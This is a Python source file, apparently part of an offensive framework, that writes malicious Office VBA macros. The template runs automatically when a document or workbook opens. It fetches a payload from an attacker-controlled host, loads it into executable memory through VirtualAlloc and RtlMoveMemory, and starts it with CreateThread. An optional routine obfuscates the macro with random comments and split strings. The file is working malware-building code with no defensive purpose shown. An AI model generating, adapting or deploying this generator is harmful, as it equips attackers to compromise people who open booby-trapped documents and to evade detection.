"""
VBA Generator — Generate VBA macro payloads
"""

import os
import base64
import random
import string
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class VBAConfig(StagerConfig):
    """VBA configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_auto_open: bool = True
    use_document_open: bool = True
    obfuscate: bool = False


class VBAGenerator:
    """
    Generate VBA macro payloads
    
    Methods:
    - AutoOpen macro
    - Document_Open macro
    - Workbook_Open macro
    - Obfuscated macro
    """
    
    def __init__(self, config: Optional[VBAConfig] = None):
        self.config = config or VBAConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[VBAConfig] = None) -> Tuple[str, str]:
        """
        Generate a VBA macro
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_macro()
    
    def _generate_macro(self) -> Tuple[str, str]:
        """Generate VBA macro"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        url = f"http://{lhost}:{lport}/beacon/stager"
        
        code = f'''
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDest As LongPtr, ByRef lSource As Any, ByVal lLength As Long) As LongPtr

Sub AutoOpen()
    ExecutePayload
End Sub

Sub Document_Open()
    ExecutePayload
End Sub

Sub Workbook_Open()
    ExecutePayload
End Sub

Sub ExecutePayload()
    Dim url As String: url = "{url}"
    Dim xmlhttp As Object: Set xmlhttp = CreateObject("MSXML2.XMLHTTP")
    xmlhttp.Open "GET", url, False
    xmlhttp.Send
    Dim payload As Variant: payload = xmlhttp.responseBody
    
    Dim buffer As LongPtr: buffer = VirtualAlloc(0, UBound(payload) + 1, &H3000, &H40)
    Call RtlMoveMemory(buffer, VarPtr(payload(0)), UBound(payload) + 1)
    Call CreateThread(0, 0, buffer, 0, 0, 0)
End Sub
'''
        
        if self.config.obfuscate:
            code = self._obfuscate(code)
        
        filename = "stager.vba"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(code)
        
        return filename, code
    
    def _obfuscate(self, code: str) -> str:
        """Obfuscate VBA code"""
        lines = code.split('\n')
        obfuscated = []
        
        for line in lines:
            if line.strip() and not line.strip().startswith("'") and "Sub" not in line and "Function" not in line:
                # Add random comments
                comment = "' " + ''.join(random.choices(string.ascii_letters + string.digits, k=random.randint(10, 30)))
                obfuscated.append(line + " " + comment)
            else:
                obfuscated.append(line)
        
        # Split strings
        import re
        def split_string(match):
            s = match.group(0)
            if len(s) > 10:
                parts = [s[i:i+3] for i in range(0, len(s), 3)]
                return '"' + '" & "'.join(parts) + '"'
            return s
        
        return '\n'.join(re.sub(r'"[^"]*"', split_string, line) for line in obfuscated)
